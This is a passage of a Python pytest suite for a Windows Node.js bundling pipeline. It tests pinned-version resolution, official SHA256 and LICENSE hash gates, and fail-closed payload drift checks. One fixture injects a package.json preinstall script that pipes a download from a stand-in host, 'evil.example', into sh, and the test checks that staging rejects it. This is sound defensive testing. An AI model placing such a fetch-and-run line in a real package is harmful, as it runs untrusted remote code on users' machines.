"""Windows Node ^24.24 bundle: resolution order + fail-closed gates.

Real files and real subprocesses only (fake Node = a real executable
script printing a version, same form as the pack-sbom staging tests);
no mocks of the resolution/validation logic itself.

Contract under test (single surfaces):
* Node resolution: explicit > bundled runtime-node/ > system PATH,
  exactly one implementation (SidecarConfig.node_resolution).
* A bundled runtime must be exactly the pinned 24.24.0; wrong or
  broken bundled Node refuses startup and never falls back to system.
* The manifest registers the official Node SHA256 set
  (SHASUMS256.txt) and the validator rejects missing/malformed/
  version-mismatched registrations.
* stage_payload.copy_sidecar verifies a staged node.exe against the
  registered official hash before it can enter a payload.
"""

from __future__ import annotations

import hashlib
import importlib.util
import json
import os
import sys
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO_ROOT))

from src.dual_engine.manifest import validate_manifest  # noqa: E402
from src.dual_engine.protocol import ErrorCode, SidecarError  # noqa: E402
from src.dual_engine.supervisor import (  # noqa: E402
    SidecarConfig,
    SidecarSupervisor,
)

PIN = "24.24.0"
OFFICIAL_NODE_EXE_SHA256 = (
    "48d1892809ac34d21aed7b21b3fbf6d6a4273b34a6637215e02f2d8fcefcb38e"
)
# Eleventh C: official LICENSE full-text hash (from the
# SHASUMS256-verified official distribution LICENSE).
OFFICIAL_LICENSE_SHA256 = (
    "0d3371e921ea91519c5fb046f169eb2fb3ac3a9cee53d06a7e87604425dc491b"
)
# Eighteenth C: the zip/arm64 official hashes were registered
# in three surfaces but pinned in none -- a coordinated drift
# of manifest + SBOM + root SBOM passed every gate. Pin them
# here like the exe/LICENSE hashes (validator stays
# stand-in-friendly for the staging fixtures).
OFFICIAL_ZIP_SHA256 = (
    "97cde0e6f2bfc44422cdb37ea507ca06f257b8bd70852ee532d44684e46561fc"
)
OFFICIAL_ARM64_SHA256 = (
    "d195496fd982b3eb399836039a4e94a110c887aa500d33ac3e4c0a4f347de096"
)
_OFFICIAL_LICENSE_HEAD = (
    "Node.js is licensed for use as follows:\n\n\"\"\"\n"
    "Copyright Node.js contributors. All rights reserved.\n")


def _manifest() -> dict:
    return json.loads(
        (REPO_ROOT / "packaging/dual-engine-manifest.json").read_text(
            encoding="utf-8"))


def _fake_node(path: Path, version: str) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(f"#!/bin/sh\necho v{version}\n", encoding="utf-8")
    path.chmod(0o755)
    return path


def _load(name: str, rel: str):
    spec = importlib.util.spec_from_file_location(name, REPO_ROOT / rel)
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    spec.loader.exec_module(module)
    return module


# -- resolution order ---------------------------------------------------

def test_resolution_bundled_beats_system(tmp_path):
    bundled = _fake_node(tmp_path / "runtime-node" / "node", PIN)
    config = SidecarConfig(program_root=tmp_path)
    assert config.node_resolution() == (str(bundled), "bundled")


def test_resolution_system_when_no_bundle(tmp_path):
    config = SidecarConfig(program_root=tmp_path)
    assert config.node_resolution() == ("node", "system")


def test_resolution_explicit_beats_bundled(tmp_path):
    _fake_node(tmp_path / "runtime-node" / "node", PIN)
    config = SidecarConfig(
        node_executable="/opt/node/bin/node", program_root=tmp_path)
    assert config.node_resolution() == ("/opt/node/bin/node", "explicit")


def test_resolution_prefers_node_exe_name(tmp_path):
    exe = _fake_node(tmp_path / "runtime-node" / "node.exe", PIN)
    _fake_node(tmp_path / "runtime-node" / "node", PIN)
    config = SidecarConfig(program_root=tmp_path)
    assert config.node_resolution() == (str(exe), "bundled")


# -- bundled version gate: exact pin, fail-closed, no fallback ----------

def test_bundled_exact_pin_passes_verify(tmp_path):
    _fake_node(tmp_path / "runtime-node" / "node", PIN)
    sup = SidecarSupervisor(SidecarConfig(program_root=tmp_path))
    sup._verify_node()
    assert sup._node_version == f"v{PIN}"


@pytest.mark.parametrize("version", ["24.22.1", "24.23.9", "24.24.1",
                                     "25.0.0"])
def test_bundled_wrong_version_refused_no_fallback(tmp_path, version):
    _fake_node(tmp_path / "runtime-node" / "node", version)
    sup = SidecarSupervisor(SidecarConfig(program_root=tmp_path))
    with pytest.raises(SidecarError) as excinfo:
        sup._verify_node()
    assert excinfo.value.code == ErrorCode.NODE_VERSION_UNSUPPORTED
    assert "bundled" in str(excinfo.value)


def test_bundled_broken_executable_refused(tmp_path):
    broken = tmp_path / "runtime-node" / "node"
    broken.parent.mkdir(parents=True)
    broken.write_text("not an executable\n", encoding="utf-8")
    broken.chmod(0o644)
    sup = SidecarSupervisor(SidecarConfig(program_root=tmp_path))
    with pytest.raises(SidecarError):
        sup._verify_node()


def test_explicit_below_floor_refused(tmp_path):
    old = _fake_node(tmp_path / "node", "24.15.0")
    sup = SidecarSupervisor(SidecarConfig(node_executable=str(old)))
    with pytest.raises(SidecarError) as excinfo:
        sup._verify_node()
    assert excinfo.value.code == ErrorCode.NODE_VERSION_UNSUPPORTED


def test_explicit_dev_version_above_floor_allowed(tmp_path):
    # Dev checkout tolerance floor >=24.16<25 (local gap registered in
    # the manifest); only the bundled supply chain is exact-pin.
    dev = _fake_node(tmp_path / "node", "24.22.1")
    sup = SidecarSupervisor(SidecarConfig(node_executable=str(dev)))
    sup._verify_node()
    assert sup._node_version == "v24.22.1"


# -- manifest official SHA256 registration ------------------------------

def test_manifest_registers_official_sha256():
    manifest = _manifest()
    assert validate_manifest(manifest) == []
    sha = manifest["node"]["official_sha256"]
    assert sha["win-x64/node.exe"] == OFFICIAL_NODE_EXE_SHA256
    assert sha[f"node-v{PIN}-win-x64.zip"] == OFFICIAL_ZIP_SHA256
    assert sha["win-arm64/node.exe"] == OFFICIAL_ARM64_SHA256
    assert manifest["node"]["license_sha256"] == OFFICIAL_LICENSE_SHA256
    assert manifest["node"]["shasums_url"] == (
        f"https://nodejs.org/dist/v{PIN}/SHASUMS256.txt")
    assert manifest["bundling"]["status"] == "bundled"
    assert manifest["bundling"]["formal_package_built"] is False


@pytest.mark.parametrize("mutate", [
    lambda m: m["node"].pop("official_sha256"),
    lambda m: m["node"].update(official_sha256={}),
    lambda m: m["node"]["official_sha256"].pop("win-x64/node.exe"),
    lambda m: m["node"]["official_sha256"].update(
        {"win-x64/node.exe": "not-a-hash"}),
    lambda m: m["node"]["official_sha256"].update(
        {"win-x64/node.exe": "A" * 64}),
    lambda m: m["node"].update(
        shasums_url="https://example.invalid/SHASUMS256.txt"),
    lambda m: m["node"]["official_sha256"].update(
        {"node-v24.22.1-win-x64.zip": "0" * 64}),
    # Seventh C: payload surface drift must fail validation too.
    lambda m: m["bundling"].update(payload_paths=["sidecar/"]),
    lambda m: m["bundling"].update(status="registered"),
    lambda m: m["node"].update(payload_license="runtime-node/LIC"),
    lambda m: m["node"].update(engines=">=24.16 <25"),
    lambda m: m["sidecar"].update(entry="sidecar/src/main.ts"),
    # Eighth C: registered hash set is exactly three keys; license/
    # name/pin-surface/sbom/health-check drift must fail too.
    lambda m: m["node"]["official_sha256"].pop(
        "node-v24.24.0-win-x64.zip"),
    lambda m: m["node"]["official_sha256"].pop("win-arm64/node.exe"),
    lambda m: m["node"]["official_sha256"].update(
        {"win-x64/node.lib": "0" * 64}),
    lambda m: m["node"].update(license="Apache-2.0"),
    lambda m: m["python"].update(license="MIT"),
    lambda m: m["sidecar"].update(name="@jarvis/dual-engine-sidecar"),
    lambda m: m["node"].update(pin_surfaces=[".nvmrc"]),
    lambda m: m["sbom"].update(registration="compliance/other.json"),
    lambda m: m["upgrade"]["health_gate"].update(
        checks=["python_imports"]),
    lambda m: m["upgrade"]["rollback"].update(
        previous_manifest="packaging/prev.json"),
    # Tenth C: unknown/missing registration keys and malformed
    # sections must fail closed as errors, never crash or drift.
    lambda m: m.update(extra_registration={}),
    lambda m: m["node"].update(extra_pin="24.24.0"),
    lambda m: m["node"].pop("local_gap"),
    lambda m: m.update(node="24.24.0"),
    lambda m: m["upgrade"].update(health_gate="ready"),
    lambda m: m["authority"].update(extra_owner="sidecar"),
    # Eleventh C: LICENSE hash registration is required + 64-hex.
    lambda m: m["node"].pop("license_sha256"),
    lambda m: m["node"].update(license_sha256="not-a-hash"),
    # Twelfth C: text registration fields must be non-empty
    # strings, not silently-drifted non-string values.
    lambda m: m["node"].update(local_gap=123),
    lambda m: m["node"].update(sha256_note=None),
    lambda m: m["python"].update(note=["x"]),
    lambda m: m["bundling"].update(note=""),
    lambda m: m["bundling"].update(node_runtime_source=42),
    lambda m: m["sidecar"].update(npm_dependencies=["none"]),
    # Thirteenth C: canonical registration forms -- bool schema,
    # whitespace/leading-zero versions, a "none; ..." dependency
    # registration and non-finite health timeouts all passed the
    # validator while every other surface read them differently.
    lambda m: m.update(schema_version=True),
    lambda m: m["node"].update(version=" 24.24.0 "),
    lambda m: m["node"].update(version="024.24.0"),
    lambda m: m["python"].update(version="03.12.14"),
    lambda m: m["sidecar"].update(
        npm_dependencies="none; actually lodash"),
    lambda m: m["upgrade"]["health_gate"].update(
        timeout_seconds=float("nan")),
    lambda m: m["upgrade"]["health_gate"].update(
        timeout_seconds=float("inf")),
])
def test_manifest_sha256_registration_fail_closed(mutate):
    manifest = _manifest()
    mutate(manifest)
    errors = validate_manifest(manifest)
    assert errors, "tampered SHA256 registration must be rejected"


def test_sbom_registration_matches_manifest_hashes():
    registration = json.loads(
        (REPO_ROOT / "compliance/DUAL-ENGINE-SBOM.json").read_text(
            encoding="utf-8"))
    assert registration["status"] == "bundled"
    assert registration["formal_package_built"] is False
    node = next(c for c in registration["components"]
                if c["name"] == "node")
    assert node["version"] == PIN
    assert node["official_sha256"] == _manifest()["node"]["official_sha256"]
    assert node["license_sha256"] == OFFICIAL_LICENSE_SHA256


# -- stage_payload node.exe hash gate ------------------------------------

def test_stage_payload_rejects_unofficial_node_exe(tmp_path):
    stage = _load("pack_stage_payload_nodebundle",
                  "packaging/stage_payload.py")
    app = tmp_path / "app"
    app.mkdir()
    staging = tmp_path / "node-runtime"
    staging.mkdir()
    (staging / "LICENSE").write_text(_OFFICIAL_LICENSE_HEAD, encoding="utf-8")
    (staging / "node.exe").write_bytes(b"not the official node.exe")
    with pytest.raises(SystemExit, match="SHA256"):
        stage.copy_sidecar(
            app, require_node_runtime=True, node_runtime_dir=staging,
            go_engine_bin=_fake_pe(
                tmp_path / "bin" / "jarvis-go-engine.exe"))
    assert not (app / "runtime-node/node.exe").exists()


def test_stage_payload_accepts_registered_hash(tmp_path, monkeypatch):
    stage = _load("pack_stage_payload_nodebundle2",
                  "packaging/stage_payload.py")
    app = tmp_path / "app"
    app.mkdir()
    staging = tmp_path / "node-runtime"
    staging.mkdir()
    (staging / "LICENSE").write_text(_OFFICIAL_LICENSE_HEAD, encoding="utf-8")
    payload = b"stand-in bytes whose hash we register for this test"
    (staging / "node.exe").write_bytes(payload)
    manifest = _manifest()
    manifest["node"]["official_sha256"]["win-x64/node.exe"] = (
        hashlib.sha256(payload).hexdigest())
    manifest["node"]["license_sha256"] = hashlib.sha256(
        _OFFICIAL_LICENSE_HEAD.encode()).hexdigest()
    manifest_path = tmp_path / "dual-engine-manifest.json"
    manifest_path.write_text(
        json.dumps(manifest, ensure_ascii=False), encoding="utf-8")
    monkeypatch.setattr(stage, "DUAL_ENGINE_MANIFEST", manifest_path)
    # Tenth C: post-copy gate cross-checks SBOM node hash against
    # the manifest, so the fixture registration registers the same
    # stand-in hash (real tree: both carry the official hash).
    registration = json.loads(
        (REPO_ROOT / "compliance/DUAL-ENGINE-SBOM.json").read_text(
            encoding="utf-8"))
    for entry in registration["components"]:
        if entry.get("name") == "node":
            entry["official_sha256"]["win-x64/node.exe"] = (
                hashlib.sha256(payload).hexdigest())
            entry["license_sha256"] = manifest["node"]["license_sha256"]
    sbom_path = tmp_path / "DUAL-ENGINE-SBOM.json"
    sbom_path.write_text(json.dumps(registration), encoding="utf-8")
    monkeypatch.setattr(
        stage, "DUAL_ENGINE_SBOM_REGISTRATION", sbom_path)
    info = stage.copy_sidecar(
        app, require_node_runtime=True, node_runtime_dir=staging,
        go_engine_bin=_fake_pe(
            tmp_path / "bin" / "jarvis-go-engine.exe"))
    assert info["node_runtime_sha256"] == "official-verified"
    assert (app / "runtime-node/node.exe").read_bytes() == payload
    assert (app / "runtime-node/LICENSE").is_file()
    assert "runtime-node/node.exe" in stage._INSTALL_REQUIRED_PATHS
    assert "sidecar/src/server.ts" in stage._INSTALL_REQUIRED_PATHS


def test_windows_ci_stages_pinned_node_with_official_hash_gate():
    """CI staging contract: setup-node pin, manifest hash gate at
    staging time, sidecar tests on the pinned runtime, and the
    payload checklist carries the sidecar cores + SBOM. Staging
    only -- the workflow still publishes no Release by itself."""
    workflow = (REPO_ROOT / ".github" / "workflows"
                / "windows-installer.yml").read_text(encoding="utf-8")
    assert 'node-version: "24.24.0"' in workflow
    assert "official_sha256" in workflow
    assert "license_sha256" in workflow
    assert "Get-FileHash" in workflow
    assert 'node --test "sidecar/src/**/*.test.ts"' in workflow
    for entry in ("runtime-node\\node.exe", "runtime-node\\LICENSE",
                  "sidecar\\src\\server.ts",
                  "compliance\\DUAL-ENGINE-SBOM.json",
                  "packaging\\dual-engine-manifest.json"):
        assert entry in workflow, entry
    # Payload sidecar set equality, not a hand-maintained TS spot
    # list (seventh C: spot lists miss every new core).
    assert "Compare-Object $srcSet $paySet" in workflow
    assert "sidecar payload set != source non-test set" in workflow


def test_stage_payload_rejects_fake_license(tmp_path, monkeypatch):
    """A hash-registered node.exe with a non-official LICENSE must
    not enter the payload claiming the official license text."""
    stage = _load("pack_stage_payload_nodebundle3",
                  "packaging/stage_payload.py")
    app = tmp_path / "app"
    app.mkdir()
    staging = tmp_path / "node-runtime"
    staging.mkdir()
    (staging / "LICENSE").write_text("MIT\n" * 200, encoding="utf-8")
    payload = b"stand-in bytes whose hash we register for this test"
    (staging / "node.exe").write_bytes(payload)
    manifest = _manifest()
    manifest["node"]["official_sha256"]["win-x64/node.exe"] = (
        hashlib.sha256(payload).hexdigest())
    manifest_path = tmp_path / "dual-engine-manifest.json"
    manifest_path.write_text(
        json.dumps(manifest, ensure_ascii=False), encoding="utf-8")
    monkeypatch.setattr(stage, "DUAL_ENGINE_MANIFEST", manifest_path)
    # Sixteenth C: stage gates the SBOM registration on every
    # path, so the fixture registers the same stand-in hash
    # there too (real tree: both carry the official hash) --
    # the refusal under test is the LICENSE gate itself.
    registration = json.loads(
        (REPO_ROOT / "compliance/DUAL-ENGINE-SBOM.json").read_text(
            encoding="utf-8"))
    for entry in registration["components"]:
        if entry.get("name") == "node":
            entry["official_sha256"]["win-x64/node.exe"] = (
                hashlib.sha256(payload).hexdigest())
    sbom_path = tmp_path / "DUAL-ENGINE-SBOM.json"
    sbom_path.write_text(json.dumps(registration), encoding="utf-8")
    monkeypatch.setattr(
        stage, "DUAL_ENGINE_SBOM_REGISTRATION", sbom_path)
    with pytest.raises(SystemExit, match="LICENSE"):
        stage.copy_sidecar(
            app, require_node_runtime=True, node_runtime_dir=staging,
            go_engine_bin=_fake_pe(
                tmp_path / "bin" / "jarvis-go-engine.exe"))
    assert not (app / "runtime-node/LICENSE").exists()


def test_probe_tree_never_copies_non_exe_staging(tmp_path):
    """Linux probe (require=False): a staged non-exe `node` script
    self-certifying v24.24.0 via --version must not be copied into
    runtime-node/ -- the probe tree must not impersonate the
    Windows runtime surface. Sidecar sources still stage."""
    if sys.platform == "win32":
        pytest.skip("probe-tree staging is the Linux path")
    stage = _load("pack_stage_payload_nodebundle4",
                  "packaging/stage_payload.py")
    app = tmp_path / "app"
    app.mkdir()
    staging = tmp_path / "node-runtime"
    staging.mkdir()
    (staging / "LICENSE").write_text(
        _OFFICIAL_LICENSE_HEAD, encoding="utf-8")
    _fake_node(staging / "node", PIN)
    info = stage.copy_sidecar(
        app, require_node_runtime=False, node_runtime_dir=staging)
    assert info["node_runtime"] == "skipped-non-exe-staging"
    assert not (app / "runtime-node").exists()
    assert (app / "sidecar/src/budget-policy.ts").is_file()


def _minimal_sidecar(tmp_path, package_extra=None, stray=None):
    sidecar = tmp_path / "sidecar"
    (sidecar / "src").mkdir(parents=True)
    package = {"description": "minimal sidecar fixture",
               "name": "jarvis-node-sidecar", "version": "1.0.0",
               "private": True, "type": "module",
               "scripts": {"start": "node src/server.ts"},
               "engines": {"node": ">=24.24.0 <25"}}
    package.update(package_extra or {})
    (sidecar / "package.json").write_text(
        json.dumps(package), encoding="utf-8")
    (sidecar / "src" / "server.ts").write_text(
        "export {};", encoding="utf-8")
    # Static registration files (fourteenth C): stage refuses a
    # source without the pin surface / tsconfig / NOTICE.
    (sidecar / ".nvmrc").write_text(PIN + "\n", encoding="utf-8")
    for name in ("tsconfig.json", "NOTICE.md"):
        (sidecar / name).write_bytes(
            (REPO_ROOT / "sidecar" / name).read_bytes())
    if stray:
        (sidecar / stray).write_text("secret", encoding="utf-8")
    return sidecar


def test_stage_payload_rejects_stray_sidecar_file(tmp_path, monkeypatch):
    """A stray non-allowlist file in sidecar/ must not ship: the
    payload==source equality gate alone would carry it verbatim."""
    stage = _load("pack_stage_payload_nodebundle5",
                  "packaging/stage_payload.py")
    monkeypatch.setattr(
        stage, "SIDECAR_DIR",
        _minimal_sidecar(tmp_path, stray="token.txt"))
    app = tmp_path / "app"
    app.mkdir()
    with pytest.raises(SystemExit, match="token.txt"):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=tmp_path / "empty")


@pytest.mark.parametrize("extra", [
    {"devDependencies": {"left-pad": "1.0.0"}},
    {"engines": {"node": "<24.24"}},
])
def test_stage_payload_rejects_dep_or_engines_drift(
        tmp_path, monkeypatch, extra):
    stage = _load("pack_stage_payload_nodebundle6",
                  "packaging/stage_payload.py")
    monkeypatch.setattr(
        stage, "SIDECAR_DIR", _minimal_sidecar(tmp_path, extra))
    app = tmp_path / "app"
    app.mkdir()
    with pytest.raises(SystemExit):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=tmp_path / "empty")


def test_probe_tree_clears_stale_runtime_node(tmp_path):
    """Reused payload tree: a stale runtime-node/node.exe must not
    survive a probe staging that skips the runtime (impersonation)."""
    if sys.platform == "win32":
        pytest.skip("probe-tree staging is the Linux path")
    stage = _load("pack_stage_payload_nodebundle7",
                  "packaging/stage_payload.py")
    app = tmp_path / "app"
    (app / "runtime-node").mkdir(parents=True)
    (app / "runtime-node" / "node.exe").write_bytes(b"stale")
    (app / "runtime-node" / "evil.dll").write_bytes(b"stale")
    staging = tmp_path / "node-runtime"
    staging.mkdir()
    (staging / "LICENSE").write_text(
        _OFFICIAL_LICENSE_HEAD, encoding="utf-8")
    _fake_node(staging / "node", PIN)
    info = stage.copy_sidecar(
        app, require_node_runtime=False, node_runtime_dir=staging)
    assert info["node_runtime"] == "skipped-non-exe-staging"
    assert not (app / "runtime-node").exists()


@pytest.mark.parametrize("extra", [
    {"name": "@jarvis/dual-engine-sidecar"},
    {"private": False},
    {"type": "commonjs"},
    {"scripts": {"start": "node dist/server.js"}},
    # Twelfth C: extra scripts / unknown keys / extra engines /
    # malformed dependency fields must fail closed, not ship.
    {"scripts": {"start": "node src/server.ts",
                 "preinstall": "curl evil.example | sh"}},
    {"bin": {"jarvis-sidecar": "evil.ts"}},
    {"engines": {"node": ">=24.24.0 <25", "npm": ">=10"}},
    {"dependencies": 123},
])
def test_stage_payload_rejects_package_identity_drift(
        tmp_path, monkeypatch, extra):
    """Eighth C: package.json identity (single name/private/module/
    start) is the supervisor launch form; drift must not ship."""
    stage = _load("pack_stage_payload_nodebundle8",
                  "packaging/stage_payload.py")
    monkeypatch.setattr(
        stage, "SIDECAR_DIR", _minimal_sidecar(tmp_path, extra))
    app = tmp_path / "app"
    app.mkdir()
    with pytest.raises(SystemExit):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=tmp_path / "empty")


def test_probe_tree_partial_staging_aborts(tmp_path):
    """Eighth C: partial staging (LICENSE only) is an operator
    error, not 'not staged' -- the probe tree must not silently
    skip it as skipped-windows-only."""
    stage = _load("pack_stage_payload_nodebundle9",
                  "packaging/stage_payload.py")
    app = tmp_path / "app"
    app.mkdir()
    staging = tmp_path / "node-runtime"
    staging.mkdir()
    (staging / "LICENSE").write_text(
        _OFFICIAL_LICENSE_HEAD, encoding="utf-8")
    with pytest.raises(SystemExit, match="暂存不完整"):
        stage.copy_sidecar(app, require_node_runtime=False,
                           node_runtime_dir=staging)


def test_probe_tree_clears_stale_sidecar(tmp_path):
    """Eighth C: reused payload tree stale sidecar files are
    cleared like runtime-node (staging is re-entrant), and the
    payload set still equals the source non-test set."""
    if sys.platform == "win32":
        pytest.skip("probe-tree staging is the Linux path")
    stage = _load("pack_stage_payload_nodebundle10",
                  "packaging/stage_payload.py")
    app = tmp_path / "app"
    (app / "sidecar" / "src").mkdir(parents=True)
    (app / "sidecar" / "src" / "stale-core.ts").write_text(
        "export {};", encoding="utf-8")
    info = stage.copy_sidecar(
        app, require_node_runtime=False,
        node_runtime_dir=tmp_path / "empty")
    assert info["node_runtime"] == "skipped-windows-only"
    assert not (app / "sidecar" / "src" / "stale-core.ts").exists()
    assert (app / "sidecar" / "src" / "server.ts").is_file()


# -- post-assembly payload gate (ninth C) --------------------------------
# stage_payload hash-gates staging, but every gate after assembly only
# checked existence (smoke checked nothing): a swapped node.exe, a
# manifest edited to pair with it, leaked sidecar tests or an extra
# runtime-node binary shipped silently. dual_engine_payload is the
# one post-assembly check smoke/verify/make_release/windows CI share.

def _payload_tree(tmp_path):
    """A minimal good payload tree + matching source root.

    The fake exe hash is registered in the tree's own manifest and
    the source root carries byte-identical manifest/SBOM, mirroring
    a real staged payload (official exe is not in the repo)."""
    import shutil as _shutil

    app = tmp_path / "app"
    source = tmp_path / "source"
    exe = app / "runtime-node" / "node.exe"
    exe.parent.mkdir(parents=True)
    exe.write_bytes(b"fake official node.exe bytes")
    (app / "runtime-node" / "LICENSE").write_text(
        _OFFICIAL_LICENSE_HEAD, encoding="utf-8")
    _fake_pe(app / "go-engine" / "bin" / "jarvis-go-engine.exe")
    manifest = _manifest()
    manifest["node"]["official_sha256"]["win-x64/node.exe"] = \
        hashlib.sha256(exe.read_bytes()).hexdigest()
    manifest["node"]["license_sha256"] = hashlib.sha256(
        _OFFICIAL_LICENSE_HEAD.encode()).hexdigest()
    registration = json.loads(
        (REPO_ROOT / "compliance/DUAL-ENGINE-SBOM.json").read_text(
            encoding="utf-8"))
    for entry in registration["components"]:
        if entry.get("name") == "node":
            entry["official_sha256"]["win-x64/node.exe"] = \
                manifest["node"]["official_sha256"]["win-x64/node.exe"]
            entry["license_sha256"] = manifest["node"]["license_sha256"]
    for root in (app, source):
        (root / "packaging").mkdir(parents=True, exist_ok=True)
        (root / "packaging" / "dual-engine-manifest.json").write_text(
            json.dumps(manifest), encoding="utf-8")
        (root / "compliance").mkdir(parents=True, exist_ok=True)
        (root / "compliance" / "DUAL-ENGINE-SBOM.json").write_text(
            json.dumps(registration), encoding="utf-8")
        # Source sidecar mirror (tenth C): the gate now requires
        # the payload set to equal the source non-test set byte
        # for byte, including a non-entry core.
        (root / "sidecar" / "src").mkdir(parents=True)
        _shutil.copy2(REPO_ROOT / "sidecar/package.json",
                      root / "sidecar" / "package.json")
        _shutil.copy2(REPO_ROOT / "sidecar/.nvmrc",
                      root / "sidecar" / ".nvmrc")
        for name in ("tsconfig.json", "NOTICE.md"):
            _shutil.copy2(REPO_ROOT / "sidecar" / name,
                          root / "sidecar" / name)
        # Sixteenth C: shipped cores must be reachable from the
        # entry, so the fixture server imports its one core.
        (root / "sidecar" / "src" / "server.ts").write_text(
            'import "./budget-policy.ts";\nexport {};',
            encoding="utf-8")
        (root / "sidecar" / "src" / "budget-policy.ts").write_text(
            "export const budget = 1;", encoding="utf-8")
    return app, source


def test_post_assembly_gate_accepts_good_tree(tmp_path):
    gate = _load("pack_dual_engine_payload9",
                 "packaging/dual_engine_payload.py")
    app, source = _payload_tree(tmp_path)
    assert gate.check_dual_engine_payload(app, source_root=source) == []
    # Eleventh C: CRLF line endings are the same official text
    # (win zip byte form unverified); normalized hash still passes.
    (app / "runtime-node" / "LICENSE").write_bytes(
        _OFFICIAL_LICENSE_HEAD.replace("\n", "\r\n").encode())
    assert gate.check_dual_engine_payload(app, source_root=source) == []


@pytest.mark.parametrize("mutate,needle", [
    ("swap_exe", "SHA256"),
    ("tamper_manifest", "字节不一致"),
    ("extra_runtime", "runtime-node 随包集"),
    ("test_leak", "测试文件误入"),
    ("fake_license", "LICENSE"),
    ("stray_sidecar", "非白名单"),
    # Tenth C: deleting/tampering a non-entry core, SBOM drift
    # against the manifest, and malformed structures must all
    # fail closed in the one post-assembly gate.
    ("missing_core", "随包集与源非测试全集不一致"),
    ("tamper_core", "字节不一致"),
    ("sbom_drift", "SBOM node 组件"),
    ("malformed_manifest", "必须是 JSON 对象"),
    ("malformed_package", "必须是 JSON 对象"),
    # Eleventh C: truncated LICENSE (shape head intact), duplicate
    # SBOM component, and manifest+SBOM drifting together below
    # the pin floor must all fail the one post-assembly gate.
    ("truncated_license", "LICENSE SHA256"),
    ("sbom_duplicate", "重名"),
    ("manifest_floor_drift", "登记不合规"),
    # Twelfth C: node_modules code, extra package scripts,
    # malformed/drifted SBOM registration, symlinked manifest,
    # and empty-directory residue must all fail the one gate.
    ("node_modules_leak", "node_modules"),
    ("package_preinstall", "scripts 应恰为"),
    ("sbom_junk_component", "components 条目"),
    ("sbom_node_source_drift", "SBOM node 组件"),
    ("sbom_top_drift", "顶层键集"),
    ("manifest_symlink", "符号链接"),
    ("runtime_empty_dir", "子目录"),
    ("sidecar_empty_dir", "空目录"),
    # Thirteenth C: payload ancestor directories as symlinks,
    # non-regular entries, duplicate JSON keys (parsers disagree
    # on last-wins), SBOM/package text-shape drift and a drifted
    # sidecar .nvmrc pin surface must all fail the one gate.
    ("sidecar_dir_symlink", "符号链接"),
    ("packaging_dir_symlink", "符号链接"),
    ("fifo_sidecar", "非普通文件"),
    ("fifo_runtime", "非普通文件"),
    ("sbom_text_types", "DUAL-ENGINE-SBOM"),
    ("package_description_int", "description"),
    ("duplicate_package_key", "无法解析"),
    ("duplicate_manifest_key", "无法解析"),
    ("nvmrc_drift", ".nvmrc"),
    # Fourteenth C: Windows-illegal/colliding sidecar paths,
    # NODE_MODULES case variant, invalid UTF-8 / empty TS,
    # tsconfig drift, missing NOTICE, junk SBOM component,
    # non-date SBOM date, sidecar license drift, lone-surrogate
    # and whitespace-only package description must all fail.
    ("case_collision", "大小写碰撞"),
    ("reserved_name", "保留名"),
    ("ads_colon", "非法字符"),
    ("node_modules_upper", "node_modules"),
    ("invalid_utf8_ts", "UTF-8"),
    ("empty_server", "TS 文件为空"),
    ("tsconfig_drift", "tsconfig"),
    ("notice_missing", "NOTICE.md"),
    ("sbom_junk_component2", "components 条目"),
    ("sbom_date_banana", "ISO 日期"),
    ("sbom_sidecar_license", "sidecar 组件"),
    ("package_surrogate", "无法解析"),
    ("package_description_space", "description"),
    ("sbom_upstream_license", "登记家族"),
    # Fifteenth C: import graph, exact shape, outer case-variant
    # squatters, SBOM field types, hardlink, NFC/NFD collision.
    ("import_bare", "裸包"),
    ("import_escape", "逃逸"),
    ("import_missing_test", "逃逸"),
    ("dynamic_import", "非字面动态"),
    ("escape_builtin", "逃逸面内置"),
    ("extra_json", "未登记形态"),
    ("root_ts", "未登记形态"),
    ("case_variant_top", "大小写变体"),
    ("sbom_field_types", "字段类型"),
    ("manifest_hardlink", "硬链接"),
    ("nfc_collision", "归一化碰撞"),
    # Sixteenth C: comment/escaped/query import evasions,
    # dynamic-code surface, orphan cores, NOTICE attribution
    # truncation, SBOM registration exactness, size ceiling,
    # trailing-dot/space variants, reserved stem spaces and
    # deeply nested registration JSON must all fail the gate.
    ("import_comment_bare", "裸包"),
    ("import_escaped_builtin", "非规范"),
    ("import_query", "逃逸"),
    ("dynamic_code", "动态代码"),
    ("orphan_core", "不可达"),
    ("notice_truncated", "未登记随包核心"),
    ("sbom_dup_component_name", "sbom_component_name 重名"),
    ("sbom_node_payload_path", "node 组件"),
    ("sbom_upstream_source", "node 专属"),
    ("sbom_paths_absolute", "字段类型"),
    ("sbom_license_file_outside", "登记文件形态"),
    ("sbom_zero_version", "全零"),
    ("huge_ts", "大小上限"),
    ("case_variant_trailing", "大小写变体"),
    ("reserved_stem_space", "保留名"),
    ("deep_sbom", "无法解析"),
    # Seventeenth C: line-comment import evasions, specifiers
    # outside the old charset, comment-split dynamic code,
    # module/https escape builtins, SBOM identity/enterprise/
    # future-date drift, and unregistered packaging/compliance
    # files (incl. a garbage rollback prev manifest).
    ("import_line_comment_bare", "裸包"),
    ("import_bang_bare", "裸包"),
    ("dynamic_code_comment", "动态代码"),
    ("escape_module", "逃逸面内置"),
    ("escape_https", "逃逸面内置"),
    ("globalthis_eval", "动态代码"),
    ("sbom_enterprise_path", "enterprise/ee"),
    ("sbom_family_mismatch", "身份漂移"),
    ("sbom_type_identity", "身份漂移"),
    ("sbom_future_date", "未来日期"),
    ("sbom_paths_duplicate", "paths 重复"),
    ("extra_packaging_file", "未登记件"),
    ("extra_compliance_file", "未登记件"),
    ("prev_manifest_garbage", "登记不合规"),
])
def test_post_assembly_gate_rejects_drift(tmp_path, mutate, needle):
    gate = _load("pack_dual_engine_payload9b",
                 "packaging/dual_engine_payload.py")
    app, source = _payload_tree(tmp_path)
    if mutate == "swap_exe":
        (app / "runtime-node" / "node.exe").write_bytes(b"swapped")
    elif mutate == "tamper_manifest":
        # Edit payload manifest hash to pair with a swapped exe:
        # source identity must still catch the pair.
        exe = app / "runtime-node" / "node.exe"
        exe.write_bytes(b"swapped")
        path = app / "packaging" / "dual-engine-manifest.json"
        manifest = json.loads(path.read_text(encoding="utf-8"))
